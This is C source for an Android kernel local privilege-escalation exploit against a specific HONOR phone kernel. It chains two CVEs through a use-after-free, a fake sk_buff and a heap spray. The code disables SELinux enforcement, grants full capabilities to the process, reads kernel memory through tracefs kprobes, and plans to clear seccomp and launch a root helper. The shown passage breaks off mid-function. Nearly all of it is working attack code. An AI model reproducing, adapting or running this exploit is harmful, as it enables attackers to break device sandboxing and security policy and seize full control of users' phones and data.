/*
 * CVE-2026-143204 Stage A + CVE-2026-143466 write-primitive hybrid.
 *
 * Target: HONOR PTP-AN10, Linux 6.6.139-android15-8-g160d27909d27,
 *         app domain uid 10343 (untrusted_app_34, Seccomp_filters=1).
 *
 * Stage 0 (caller, CVE-2026-143204): app-domain vmsplice leak gives KASLR
 *   slide and direct-map address P of a pinned user page (pageU/page).
 * Stage 1 (this file, CVE-2026-143466): IPV6_ADDRFORM stale-pinet6 child
 *   cleanup -> inet6_cleanup_sock() -> xchg(pktoptions) -> kfree_skb(P+0xf0)
 *   -> fake skb2 destructor sock_ofree -> atomic_sub(delta, sk+0x148).
 *   The freed TCPv6 parent slabs are reclaimed by IPV6_2292PKTOPTIONS
 *   (1984 B -> kmalloc-2k order-3) carrying P+0xf0 at every pktoptions
 *   residue and zero in opt/rxpmtu/ipv6_fl_list.
 * Stage 2: write #1 selinux_state.enforcing 1->0; perf leak current cred;
 *   write #2 cred->cap_effective.lo 0->0xffffffff.
 * Stage 3: tracefs kprobe reads (trigger __arm64_sys_getuid, no seccomp
 *   problem), verified writes to uid/gid/caps, current task lookup, clear
 *   TIF_SECCOMP + seccomp.mode, then fork/exec the FinaSU late-load helper.
 *
 * The fake sk_buff lives at page+0xf0 (sk_buff_fclones.skb2 layout of this
 * kernel), fclone_ref at page+0x1e0 = 2, so kfree_skbmem decrements the
 * refcount to 1 and never frees the user page.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "hybrid_143466.h"
#include "../common/ksyms_lookup.h"

#ifndef IPV6_ADDRFORM
#define IPV6_ADDRFORM 1
#endif
#ifndef IPV6_2292PKTOPTIONS
#define IPV6_2292PKTOPTIONS 6
#endif
#ifndef PR_GET_SECUREBITS
#define PR_GET_SECUREBITS 27
#endif
#ifndef PERF_SAMPLE_REGS_INTR
#define PERF_SAMPLE_REGS_INTR 0x00040000U
#endif

/* ---- 6.6.139 constants (BTF / vmlinux.elf) ---- */






#define H_K                     480
#define H_MAXPAIRS              1024
#define H_SPRAY_TARGET          14336
#define H_SPRAY_THREADS         48
#define H_SPRAY_WARM_MS         60U

#define H_TRACE_ROOT            "/sys/kernel/tracing"

/* Kernel symbols and layouts are read from the exact-release runtime profile. */
#define H_SYM_SOCK_OFREE (honor_profile_runtime()->sym_sock_ofree)
#define H_SYM_SELINUX_STATE (honor_profile_runtime()->sym_selinux_state)
#define H_SYM_GETUID (honor_profile_runtime()->honor_sym_getuid)
#define H_SYM_INIT_TASK (honor_profile_runtime()->honor_sym_init_task)
#define H_SK_OMEM_ALLOC_OFF (honor_profile_runtime()->sk_omem_alloc_off)
#define H_TCP6_INET6_OFF (honor_profile_runtime()->honor_tcp6_inet6_off)
#define H_IPV6_FL_LIST_OFF (honor_profile_runtime()->honor_ipv6_fl_list_off)
#define H_IPV6_OPT_OFF (honor_profile_runtime()->honor_ipv6_opt_off)
#define H_IPV6_PKTOPTIONS_OFF (honor_profile_runtime()->honor_ipv6_pktoptions_off)
#define H_IPV6_RXPMTU_OFF (honor_profile_runtime()->honor_ipv6_rxpmtu_off)
#define H_INET_PINET6_OFF (honor_profile_runtime()->honor_inet_pinet6_off)
#define H_SKB_SK_OFF (honor_profile_runtime()->skb_sk_off)
#define H_SKB_REFDST_OFF (honor_profile_runtime()->skb_refdst_off)
#define H_SKB_DESTRUCTOR_OFF (honor_profile_runtime()->skb_destructor_off)
#define H_SKB_NFCT_OFF (honor_profile_runtime()->skb_nfct_off)
#define H_SKB_FCLONE_BYTE (honor_profile_runtime()->skb_fclone_byte_off)
#define H_SKB_ACTIVE_EXT (honor_profile_runtime()->skb_active_extensions_off)
#define H_SKB_HEAD_OFF (honor_profile_runtime()->skb_head_off)
#define H_SKB_TRUESIZE_OFF (honor_profile_runtime()->skb_truesize_off)
#define H_SKB_USERS_OFF (honor_profile_runtime()->skb_users_off)
#define H_TCPV6_STRIDE (honor_profile_runtime()->honor_tcpv6_stride)
#define H_TCPV6_OBJS_PER_SLAB (honor_profile_runtime()->honor_tcpv6_objs_per_slab)
#define H_TCPV6_PAGES_PER_SLAB (honor_profile_runtime()->honor_tcpv6_pages_per_slab)
#define H_K2_OBJ_SIZE (honor_profile_runtime()->honor_k2_obj_size)
#define H_K2_OBJS_PER_SLAB (honor_profile_runtime()->honor_k2_objs_per_slab)
#define H_TXOPT_SIZE (honor_profile_runtime()->txopt_size)
#define H_SPRAY_OPTLEN (honor_profile_runtime()->honor_spray_optlen)
#define H_FAKE_SKB_OFF (honor_profile_runtime()->fclones_skb2_off)
#define H_FCLONE_REF_OFF (honor_profile_runtime()->fclones_ref_off)
#define H_CRED_UID_OFF (honor_profile_runtime()->cred_uid_off)
#define H_CRED_GID_OFF (honor_profile_runtime()->honor_cred_gid_off)
#define H_CRED_SUID_OFF (honor_profile_runtime()->honor_cred_suid_off)
#define H_CRED_SGID_OFF (honor_profile_runtime()->honor_cred_sgid_off)
#define H_CRED_EUID_OFF (honor_profile_runtime()->cred_euid_off)
#define H_CRED_EGID_OFF (honor_profile_runtime()->honor_cred_egid_off)
#define H_CRED_FSUID_OFF (honor_profile_runtime()->honor_cred_fsuid_off)
#define H_CRED_FSGID_OFF (honor_profile_runtime()->honor_cred_fsgid_off)
#define H_CRED_SECUREBITS_OFF (honor_profile_runtime()->cred_securebits_off)
#define H_CRED_CAP_PERM_OFF (honor_profile_runtime()->honor_cred_cap_perm_off)
#define H_CRED_CAP_EFF_OFF (honor_profile_runtime()->cred_cap_effective_off)
#define H_CRED_CAP_BSET_OFF (honor_profile_runtime()->cred_cap_bset_off)
#define H_TASK_CRED_OFF (honor_profile_runtime()->honor_task_cred_off)
#define H_TASK_TASKS_OFF (honor_profile_runtime()->honor_task_tasks_off)
#define H_TASK_PID_OFF (honor_profile_runtime()->honor_task_pid_off)
#define H_TASK_COMM_OFF (honor_profile_runtime()->honor_task_comm_off)
#define H_TASK_SECCOMP_OFF (honor_profile_runtime()->honor_task_seccomp_off)
#define H_TIF_SECCOMP (honor_profile_runtime()->honor_tif_seccomp)
#define H_HEAP_VA_MIN (honor_profile_runtime()->heap_va_min)
#define H_HEAP_VA_MAX (honor_profile_runtime()->heap_va_max)

static uint64_t g_slide;
static uint64_t g_P;
static unsigned char *g_page;
static int g_logfd = -1;
static int g_children[H_MAXPAIRS];
static int g_npairs;
static int g_children_ready;
static int g_children_held;
static int g_ci;
static int g_spray_fds[H_SPRAY_TARGET];
static int g_spray_n;
static unsigned char g_spray_buf[4096] __attribute__((aligned(64)));
static atomic_int g_spray_next;
static atomic_int g_spray_limit;
static atomic_int g_spray_stop;
static atomic_uint g_spray_done;
static atomic_uint g_spray_ok;
static atomic_uint g_spray_mask;
static atomic_uint g_spray_ops[8];

static uint64_t h_now_ms(void)
{
	struct timespec ts;

	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (uint64_t)ts.tv_sec * 1000ULL + (uint64_t)ts.tv_nsec / 1000000ULL;
}

static void hlog(const char *fmt, ...)
{
	char buf[2048];
	va_list ap;
	int n;
	uint64_t ms = h_now_ms();

	n = snprintf(buf, sizeof(buf), "[%llu.%03llu] ",
		     (unsigned long long)(ms / 1000ULL),
		     (unsigned long long)(ms % 1000ULL));
	va_start(ap, fmt);
	if (n < 0)
		n = 0;
	if (n < (int)sizeof(buf) - 2)
		n += vsnprintf(buf + n, sizeof(buf) - (size_t)n, fmt, ap);
	va_end(ap);
	if (n < 0)
		n = 0;
	if (n > (int)sizeof(buf) - 2)
		n = (int)sizeof(buf) - 2;
	buf[n++] = '\n';
	(void)!write(1, buf, (size_t)n);

}

static void h_open_log(void)
{
	/* Diagnostics already go to stdout, redirected to uar.log by run.sh. */
}

/* Hand every still-open stale-pinet6 child socket to the Stage A keeper processes.
 * This MUST run only after the last write-primitive close(): a keeper's
 * duplicate keeps the struct file alive, so a later h_close_child() would
 * merely drop the parent's reference and never run inet6_cleanup_sock (the
 * write would silently vanish). Local fds stay open. Called before the
 * unified finalizer is forked (so the independent keepers survive the
 * unprivileged parent shell and keep the reclaimed objects pinned), and
 * again on terminal h_park() paths where no further write can happen. */
static int h_hold_remaining_children(const char *tag)
{
	int fds[H_MAXPAIRS];
	unsigned int n = 0, i;
	int held;

	if (!g_children_ready)
		return 0;
	for (i = 0; i < (unsigned int)g_npairs && i < H_MAXPAIRS; i++) {
		if (g_children[i] >= 0)
			fds[n++] = g_children[i];
	}
	if (n == 0) {
		g_children_held = 1;
		hlog("HYBRID_KEEPER_HOLD children=0 held=1 tag=%s", tag);
		return 1;
	}
	held = uar_61821_keeper_hold_fds(fds, n);
	hlog("HYBRID_KEEPER_HOLD children=%u held=%d tag=%s", n, held, tag);
	if (held == 1)
		g_children_held = 1;
	return held;
}

__attribute__((noreturn))
static void h_park(const char *why)
{
	if (g_children_ready && !g_children_held)
		(void)h_hold_remaining_children("park");
	hlog("PARK reason=%s pid=%d uid=%d", why, (int)getpid(), (int)getuid());
	(void)signal(SIGHUP, SIG_IGN);
	(void)signal(SIGTERM, SIG_IGN);
	(void)signal(SIGINT, SIG_IGN);
	for (;;)
		(void)pause();
}

static inline void h_put_u32(void *base, size_t off, uint32_t v)
{
	memcpy((unsigned char *)base + off, &v, 4);
}

static inline void h_put_u64(void *base, size_t off, uint64_t v)
{
	memcpy((unsigned char *)base + off, &v, 8);
}

static int h_read_enforce(void)
{
	char b[32];
	int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
	ssize_t n;

	if (fd < 0)
		return -1;
	memset(b, 0, sizeof(b));
	n = read(fd, b, sizeof(b) - 1);
	close(fd);
	if (n <= 0)
		return -1;
	return atoi(b);
}

static int h_oracle_enforce0(void)
{
	return h_read_enforce() == 0;
}

struct h_cap_hdr {
	uint32_t version;
	int pid;
};
struct h_cap_dat {
	uint32_t effective, permitted, inheritable;
};

static int h_capget(struct h_cap_dat d[2])
{
	struct h_cap_hdr h;

	h.version = 0x20080522U; /* _LINUX_CAPABILITY_VERSION_3 */
	h.pid = 0;
	memset(d, 0, 2 * sizeof(struct h_cap_dat));
	return (int)syscall(SYS_capget, &h, d);
}

static int h_oracle_cap_eff0(void)
{
	struct h_cap_dat d[2];

	if (h_capget(d) != 0)
		return 0;
	return d[0].effective == 0xffffffffU;
}

static long h_meminfo_kb(const char *key)
{
	FILE *f = fopen("/proc/meminfo", "r");
	char line[256];
	size_t kl = strlen(key);
	long v = -1;

	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f)) {
		if (!strncmp(line, key, kl) && line[kl] == ':') {
			v = strtol(line + kl + 1, NULL, 10);
			break;
		}
	}
	fclose(f);
	return v;
}

static void h_build_fake_skb(uint64_t target, uint32_t delta)
{
	unsigned char *fake;
	uint64_t destr = g_slide + H_SYM_SOCK_OFREE;
	uint64_t sk = target - H_SK_OMEM_ALLOC_OFF;

	if (g_page == NULL)
		h_park("no_page");
	memset(g_page, 0, 4096);
	fake = g_page + H_FAKE_SKB_OFF;
	h_put_u64(fake, 0x00, 3); /* rb parent_color root/black */
	h_put_u64(fake, 0x08, 0);
	h_put_u64(fake, 0x10, 0);
	h_put_u64(fake, H_SKB_SK_OFF, sk);
	h_put_u64(fake, H_SKB_REFDST_OFF, 0);
	h_put_u64(fake, H_SKB_DESTRUCTOR_OFF, destr);
	h_put_u64(fake, H_SKB_NFCT_OFF, 0);
	fake[H_SKB_FCLONE_BYTE] = 0x08; /* SKB_FCLONE_CLONE */
	fake[H_SKB_ACTIVE_EXT] = 0;
	h_put_u64(fake, H_SKB_HEAD_OFF, 0);
	h_put_u32(fake, H_SKB_TRUESIZE_OFF, delta);
	h_put_u32(fake, H_SKB_USERS_OFF, 1);
	h_put_u32(g_page, H_FCLONE_REF_OFF, 2);
	__sync_synchronize();
}

static void h_build_spray_buf(uint64_t fake_addr)
{
	uint64_t hdr = H_TXOPT_SIZE;
	uint64_t pkt_abs = (uint64_t)H_TCP6_INET6_OFF + H_IPV6_PKTOPTIONS_OFF;
	unsigned int k;

	memset(g_spray_buf, 0, sizeof(g_spray_buf));
	{
		uint64_t l = sizeof(g_spray_buf);
		uint32_t z = 0;

		h_put_u64(g_spray_buf, 0, l);
		h_put_u32(g_spray_buf, 8, z);
		h_put_u32(g_spray_buf, 12, z);
	}
	for (k = 0; k < H_TCPV6_OBJS_PER_SLAB; k++) {
		uint64_t r = ((uint64_t)k * H_TCPV6_STRIDE + pkt_abs) %
			     H_K2_OBJ_SIZE;

		if (r < hdr + 16 || r - hdr + 8 > sizeof(g_spray_buf)) {
			hlog("SPRAY_BUF_FAIL residue=%llu", (unsigned long long)r);
			h_park("spray_residue");
		}
		h_put_u64(g_spray_buf, (size_t)(r - hdr), fake_addr);
	}
}

static int h_make_v6_listener(unsigned short *port)
{
	struct sockaddr_in6 sin6;
	socklen_t sl = sizeof(sin6);
	int one = 0;
	int fd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);

	if (fd < 0)
		return -1;
	if (setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &one, sizeof(one)) < 0) {
		close(fd);
		return -1;
	}
	memset(&sin6, 0, sizeof(sin6));
	sin6.sin6_family = AF_INET6;
	sin6.sin6_addr = in6addr_any;
	sin6.sin6_port = 0;
	if (bind(fd, (struct sockaddr *)&sin6, sizeof(sin6)) < 0 ||
	    listen(fd, 8) < 0 ||
	    getsockname(fd, (struct sockaddr *)&sin6, &sl) < 0) {
		close(fd);
		return -1;
	}
	*port = ntohs(sin6.sin6_port);
	return fd;
}

static int h_connect_v4(unsigned short port)
{
	struct sockaddr_in sin;
	int fd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);

	if (fd < 0)
		return -1;
	memset(&sin, 0, sizeof(sin));
	sin.sin_family = AF_INET;
	sin.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	sin.sin_port = htons(port);
	if (connect(fd, (struct sockaddr *)&sin, sizeof(sin)) < 0) {
		close(fd);
		return -1;
	}
	return fd;
}

static void h_cpu_relax(void)
{
	__asm__ __volatile__("yield" ::: "memory");
}

static void *h_spray_thread(void *opaque)
{
	(void)opaque;
	/* Global work-stealing queue: any worker on any CPU claims the next
	 * unsprayed socket.  A CPU that never runs a worker cannot strand a
	 * private chunk (the old per-CPU chunking left CPU6/7 chunks at 0 when
	 * those cores stayed paused), and the work ends as soon as every
	 * socket is claimed (no fixed 3 s deadline).  Between limit changes
	 * the workers spin in userspace, which keeps them runnable while the
	 * scheduler spreads them across all active CPUs. */
	for (;;) {
		int lim = atomic_load_explicit(&g_spray_limit, memory_order_acquire);
		int cur = atomic_load_explicit(&g_spray_next, memory_order_relaxed);

		if (cur < lim) {
			if (atomic_compare_exchange_weak_explicit(
				    &g_spray_next, &cur, cur + 1,
				    memory_order_relaxed, memory_order_relaxed)) {
				int c = sched_getcpu();
				int fd = g_spray_fds[cur];

				if (setsockopt(fd, IPPROTO_IPV6,
					       IPV6_2292PKTOPTIONS, g_spray_buf,
					       (socklen_t)H_SPRAY_OPTLEN) == 0)
					atomic_fetch_add_explicit(
						&g_spray_ok, 1, memory_order_relaxed);
				if (c >= 0 && c < 8) {
					atomic_fetch_add_explicit(
						&g_spray_ops[c], 1,
						memory_order_relaxed);
					atomic_fetch_or_explicit(
						&g_spray_mask, 1U << c,
						memory_order_relaxed);
				}
				atomic_fetch_add_explicit(
					&g_spray_done, 1, memory_order_release);
				continue;
			}
			continue;
		}
		if (atomic_load_explicit(&g_spray_stop, memory_order_acquire))
			break;
		while (atomic_load_explicit(&g_spray_limit,
					    memory_order_acquire) == lim &&
		       !atomic_load_explicit(&g_spray_stop,
					     memory_order_acquire))
			h_cpu_relax();
	}
	return NULL;
}

static int h_spray_wait_done(int target, unsigned int timeout_ms)
{
	uint64_t deadline = h_now_ms() + timeout_ms;

	while ((int)atomic_load_explicit(&g_spray_done,
					 memory_order_acquire) < target) {
		if (h_now_ms() >= deadline)
			return -1;
		usleep(50);
	}
	return 0;
}

static void h_corectl_brief(char *out, size_t outsz)
{
	static const char *const names[] = {
		"Active CPUs: ", "Need CPUs: ", "Paused: ", "Busy%: "
	};
	char buf[16384];
	int fd, n, i, cpu = -1;
	int val[8][4];

	snprintf(out, outsz, "unavail");
	fd = open("/sys/devices/system/cpu/cpu6/core_ctl/global_state",
		  O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return;
	n = (int)read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return;
	buf[n] = 0;
	for (i = 0; i < 8; i++)
		val[i][0] = val[i][1] = val[i][2] = val[i][3] = -1;
	{
		char *p = buf;

		while (*p) {
			char *nl = strchr(p, '\n');
			size_t len;

			if (nl)
				*nl = 0;
			len = strlen(p);
			if (len == 4 && p[0] == 'C' && p[1] == 'P' &&
			    p[2] == 'U' && p[3] >= '0' && p[3] <= '7' && nl)
				cpu = p[3] - '0';
			else if (cpu >= 0) {
				int k;

				for (k = 0; k < 4; k++) {
					const char *q = strstr(p, names[k]);

					if (q != NULL) {
						val[cpu][k] = atoi(q + strlen(names[k]));
						break;
					}
				}
			}
			if (!nl)
				break;
			p = nl + 1;
		}
	}
	snprintf(out, outsz, "lit=%d/%d big=%d/%d bp=%d bbusy=%d",
		 val[0][0], val[0][1], val[6][0], val[6][1],
		 val[6][2], val[6][3]);
}

/* Bitmask of CPUs that are online and not paused according to core_ctl.
 * Used to avoid the old fixed 60 ms warm sleep when the paused big cluster
 * makes 0xff unreachable (mask stays 0x3f forever). */
static unsigned int h_active_cpu_mask(void)
{
	char buf[16384];
	int fd, n, i, cpu = -1;
	int online[8], paused[8];
	unsigned int mask = 0;

	fd = open("/sys/devices/system/cpu/cpu6/core_ctl/global_state",
		  O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return 0;
	n = (int)read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return 0;
	buf[n] = 0;
	for (i = 0; i < 8; i++) {
		online[i] = 0;
		paused[i] = 0;
	}
	{
		char *p = buf;

		while (*p) {
			char *nl = strchr(p, '\n');
			char *q;

			if (nl)
				*nl = 0;
			q = p;
			while (*q == ' ' || *q == '\t')
				q++;
			if (q[0] == 'C' && q[1] == 'P' && q[2] == 'U' &&
			    q[3] >= '0' && q[3] <= '7' && nl &&
			    q[4] == 0) {
				cpu = q[3] - '0';
			} else if (cpu >= 0) {
				if (!strncmp(q, "Online:", 7))
					online[cpu] = atoi(q + 7) != 0;
				else if (!strncmp(q, "Paused:", 7))
					paused[cpu] = atoi(q + 7) != 0;
			}
			if (!nl)
				break;
			p = nl + 1;
		}
	}
	for (i = 0; i < 8; i++)
		if (online[i] && !paused[i])
			mask |= 1U << i;
	return mask;
}

/* Wait briefly for spray workers to reach every unpaused CPU (bounded 12 ms)
 * instead of sleeping a fixed 60 ms hoping for paused CPUs to come back. */
static void h_spray_warm(const char *tag)
{
	unsigned int want = h_active_cpu_mask();
	uint64_t end = h_now_ms() + 12U;
	unsigned int m0 = atomic_load(&g_spray_mask);

	if (want == 0)
		return;
	if ((m0 & want) == want)
		return;
	while (h_now_ms() < end) {
		unsigned int mask = atomic_load(&g_spray_mask);

		if ((mask & want) == want)
			break;
		usleep(1000);
	}
	hlog("SPRAY_WARM tag=%s want=0x%x before=0x%x after=0x%x",
	     tag, want, m0, atomic_load(&g_spray_mask));
}

static void h_close_child(int idx)
{
	if (idx < 0 || idx >= g_npairs)
		return;
	if (g_children[idx] >= 0) {
		close(g_children[idx]);
		g_children[idx] = -1;
	}
}

static int h_do_write_unverified(uint64_t target, uint32_t delta,
				 int (*oracle)(void), const char *name)
{
	h_build_fake_skb(target, delta);
	while (g_ci < g_npairs) {
		int idx = g_ci++;
		int t, hit = 0;

		if (g_children[idx] < 0)
			continue;
		hlog("UWRITE %s close=%d target=0x%llx delta=%u",
		     name, idx, (unsigned long long)target, delta);
		h_close_child(idx);
		/* The stale pinet6 cleanup runs synchronously in close(), so
		 * the destructor has already run when close() returns.  Check
		 * the oracle right away and keep only a 5 ms grace (was 120 ms)
		 * for an unexpectedly deferred destructor; a MISS on an unarmed
		 * child can never turn into a later write, so a long poll only
		 * burned time on every blind close (~3.3 s for 26 misses). */
		if (oracle())
			hit = 1;
		for (t = 0; !hit && t < 5; t++) {
			usleep(1000);
			if (oracle())
				hit = 1;
		}
		if (hit) {
			hlog("UWRITE %s HIT close=%d", name, idx);
			/* The oracle already observed the new value inside
			 * close(); a brief settle replaces the old 20 ms wait. */
			usleep(2000);
			return 0;
		}
		if (idx < 3 || (idx & 7) == 0) {
			char cc[96];

			h_corectl_brief(cc, sizeof(cc));
			hlog("UWRITE %s MISS close=%d corectl=%s",
			     name, idx, cc);
		} else {
			hlog("UWRITE %s MISS close=%d", name, idx);
		}
	}
	return -1;
}

/* --------------- tracefs kprobe arbitrary read --------------- */

static long h_tid(void)
{
	return (long)syscall(SYS_gettid);
}

static int h_tf_write(const char *path, const char *text)
{
	int fd = open(path, O_WRONLY | O_CLOEXEC);
	size_t len = strlen(text);
	ssize_t n;
	int rc = 0;

	if (fd < 0)
		return -errno;
	n = write(fd, text, len);
	if (n != (ssize_t)len)
		rc = -EIO;
	close(fd);
	return rc;
}

static void h_tf_trunc(const char *path)
{
	int fd = open(path, O_WRONLY | O_TRUNC | O_CLOEXEC);

	if (fd >= 0)
		close(fd);
}

static char *h_tf_read_all(const char *path, size_t *len_out)
{
	int fd = open(path, O_RDONLY | O_CLOEXEC);
	size_t cap = 1U << 20, len = 0;
	char *buf;

	if (fd < 0)
		return NULL;
	buf = malloc(cap);
	if (!buf) {
		close(fd);
		return NULL;
	}
	for (;;) {
		ssize_t n;

		if (len + 1 >= cap)
			break;
		n = read(fd, buf + len, cap - len - 1);
		if (n <= 0)
			break;
		len += (size_t)n;
	}
	close(fd);
	buf[len] = 0;
	if (len_out)
		*len_out = len;
	return buf;
}

static uint64_t h_trace_hex(const char *line, const char *key)
{
	const char *p = strstr(line, key);

	if (!p)
		return 0;
	return strtoull(p + strlen(key), NULL, 16);
}

static char *h_find_trace_line(char *text, const char *needle)
{
	char *line = text;

	while (line && *line) {
		char *nl = strchr(line, '\n');
		char *end = nl ? nl : line + strlen(line);
		char save = *end;

		*end = 0;
		if (strstr(line, needle) && strstr(line, "w0=")) {
			*end = save;
			return line;
		}
		*end = save;
		if (!nl)
			break;
		line = nl + 1;
	}
	return NULL;
}

static unsigned int g_kseq;

static int h_kread_addrs(const uint64_t *addrs, int n, uint64_t *out)
{
	char name[32], needle[40], spec[1024], path[256], filt[64];
	int i, len, got = 0, attempt;

	if (n < 1 || n > 8)
		return -1;
	g_kseq++;
	snprintf(name, sizeof(name), "hr%u", g_kseq);
	snprintf(needle, sizeof(needle), "%s:", name);
	len = snprintf(spec, sizeof(spec), "p:%s __arm64_sys_getuid", name);
	for (i = 0; i < n; i++)
		len += snprintf(spec + len, sizeof(spec) - (size_t)len,
				" w%d=@0x%llx", i,
				(unsigned long long)addrs[i]);
	snprintf(spec + len, sizeof(spec) - (size_t)len, "\n");
	snprintf(path, sizeof(path), "-:kprobes/%s\n", name);
	h_tf_write(H_TRACE_ROOT "/kprobe_events", path);
	if (h_tf_write(H_TRACE_ROOT "/kprobe_events", spec) != 0) {
		hlog("KREAD add_event_fail errno=%d", errno);
		return -1;
	}
	snprintf(filt, sizeof(filt), "common_pid == %ld\n", h_tid());
	snprintf(path, sizeof(path), H_TRACE_ROOT "/events/kprobes/%s/filter",
		 name);
	h_tf_write(path, filt);
	snprintf(path, sizeof(path), H_TRACE_ROOT "/events/kprobes/%s/enable",
		 name);
	h_tf_write(path, "1\n");
	for (attempt = 0; attempt < 4 && !got; attempt++) {
		char *buf;

		h_tf_trunc(H_TRACE_ROOT "/trace");
		h_tf_write(H_TRACE_ROOT "/tracing_on", "1\n");
		(void)syscall(SYS_getuid);
		usleep(200);
		h_tf_write(H_TRACE_ROOT "/tracing_on", "0\n");
		buf = h_tf_read_all(H_TRACE_ROOT "/trace", NULL);
		if (buf) {
			char *line = h_find_trace_line(buf, needle);

			if (line) {
				char key[16];
				int ok = 1;

				for (i = 0; i < n; i++) {
					snprintf(key, sizeof(key), "w%d=", i);
					if (!strstr(line, key)) {
						ok = 0;
						break;
					}
					out[i] = h_trace_hex(line, key);
				}
				got = ok;
			}
			free(buf);
		}
	}
	h_tf_write(H_TRACE_ROOT "/tracing_on", "0\n");
	snprintf(path, sizeof(path), H_TRACE_ROOT "/events/kprobes/%s/enable",
		 name);
	h_tf_write(path, "0\n");
	snprintf(path, sizeof(path), "-:%s\n", name);
	h_tf_write(H_TRACE_ROOT "/kprobe_events", path);
	return got ? 0 : -1;
}

static int h_kread64(uint64_t addr, uint64_t *val)
{
	return h_kread_addrs(&addr, 1, val);
}

static int h_kprobe_tcp_sk(int fd, uint64_t *sk_out)
{
	const char *kp = H_TRACE_ROOT "/kprobe_events";
	char filt[64], path[256];
	uint64_t sk = 0;
	int attempt;

	h_tf_write(kp, "-:kprobes/hgsk\n");
	if (h_tf_write(kp, "p:hgsk tcp_getsockopt sk=$arg1:x64\n") != 0) {
		hlog("KPROBE_SK add_fail errno=%d", errno);
		return -1;
	}
	snprintf(filt, sizeof(filt), "common_pid == %ld\n", h_tid());
	h_tf_write(H_TRACE_ROOT "/events/kprobes/hgsk/filter", filt);
	h_tf_write(H_TRACE_ROOT "/events/kprobes/hgsk/enable", "1\n");
	for (attempt = 0; attempt < 3 && !sk; attempt++) {
		struct tcp_info info;
		socklen_t len = sizeof(info);
		char *buf;

		h_tf_trunc(H_TRACE_ROOT "/trace");
		h_tf_write(H_TRACE_ROOT "/tracing_on", "1\n");
		memset(&info, 0, sizeof(info));
		(void)getsockopt(fd, IPPROTO_TCP, TCP_INFO, &info, &len);
		usleep(200);
		h_tf_write(H_TRACE_ROOT "/tracing_on", "0\n");
		buf = h_tf_read_all(H_TRACE_ROOT "/trace", NULL);
		if (buf) {
			char *line = strstr(buf, "hgsk:");

			while (line) {
				char *beg = line;

				while (beg > buf && beg[-1] != '\n')
					beg--;
				sk = h_trace_hex(beg, "sk=");
				if (sk)
					break;
				line = strstr(line + 5, "hgsk:");
			}
			free(buf);
		}
	}
	snprintf(path, sizeof(path), H_TRACE_ROOT "/events/kprobes/hgsk/enable");
	h_tf_write(path, "0\n");
	h_tf_write(kp, "-:hgsk\n");
	if (!sk)
		return -1;
	*sk_out = sk;
	return 0;
}

/* Current task_struct in one kprobe round instead of walking the global task
 * list (~2000 tasks x one tracefs round-trip = 6-7 s in production logs).
 * __arm64_sys_getpid passes current (SP_EL0) as arg1 to __task_pid_nr_ns;
 * the symbol is a real call in this kernel (bl __task_pid_nr_ns).  The first
 * form also fetches cred, pid, flags and seccomp.mode so h_find_task needs no
 * follow-up kread_addrs and the caller skips two more kreads; if the extended
 * fetch is rejected it falls back to the proven task-only spec. */
static uint64_t g_task_flags_val;
static uint32_t g_task_seccomp_mode;
static uint64_t g_task_kprobe_cred;
static uint32_t g_task_kprobe_pid;
static int g_task_extra_valid;

static uint64_t h_kprobe_current_task(void)
{
	const char *kp = H_TRACE_ROOT "/kprobe_events";
	char filt[64], path[256];
	uint64_t task = 0, tcred = 0, tflags = 0;
	uint32_t tpid = 0, tmode = 0;
	int attempt, ext = 1;

	h_tf_write(kp, "-:kprobes/htask\n");
	if (h_tf_write(kp,
		       "p:htask __task_pid_nr_ns task=$arg1:x64 hcred=+0x820($arg1):x64 hpid=+0x618($arg1):x32 hfl=+0($arg1):x64 hsc=+0x8e8($arg1):x32\n") != 0) {
		ext = 0;
		h_tf_write(kp, "-:kprobes/htask\n");
		if (h_tf_write(kp, "p:htask __task_pid_nr_ns task=$arg1:x64\n") != 0) {
			hlog("KPROBE_TASK add_fail errno=%d", errno);
			return 0;
		}
	}
	snprintf(filt, sizeof(filt), "common_pid == %ld\n", h_tid());
	h_tf_write(H_TRACE_ROOT "/events/kprobes/htask/filter", filt);
	h_tf_write(H_TRACE_ROOT "/events/kprobes/htask/enable", "1\n");
	for (attempt = 0; attempt < 3 && !task; attempt++) {
		char *buf;

		h_tf_trunc(H_TRACE_ROOT "/trace");
		h_tf_write(H_TRACE_ROOT "/tracing_on", "1\n");
		(void)syscall(SYS_getpid);
		usleep(200);
		h_tf_write(H_TRACE_ROOT "/tracing_on", "0\n");
		buf = h_tf_read_all(H_TRACE_ROOT "/trace", NULL);
		if (buf) {
			char *line = strstr(buf, "htask:");

			if (line) {
				task = h_trace_hex(line, "task=");
				if (task && ext && strstr(line, "hcred=") &&
				    strstr(line, "hpid=") &&
				    strstr(line, "hfl=") &&
				    strstr(line, "hsc=")) {
					tcred = h_trace_hex(line, "hcred=");
					tpid = (uint32_t)h_trace_hex(line, "hpid=");
					tflags = h_trace_hex(line, "hfl=");
					tmode = (uint32_t)h_trace_hex(line, "hsc=");
				} else {
					ext = 0;
				}
			}
			free(buf);
		}
	}
	snprintf(path, sizeof(path), H_TRACE_ROOT "/events/kprobes/htask/enable");
	h_tf_write(path, "0\n");
	h_tf_write(kp, "-:htask\n");
	if (task && ext) {
		g_task_extra_valid = 1;
		g_task_flags_val = tflags;
		g_task_seccomp_mode = tmode;
		g_task_kprobe_cred = tcred;
		g_task_kprobe_pid = tpid;
	} else {
		g_task_extra_valid = 0;
	}
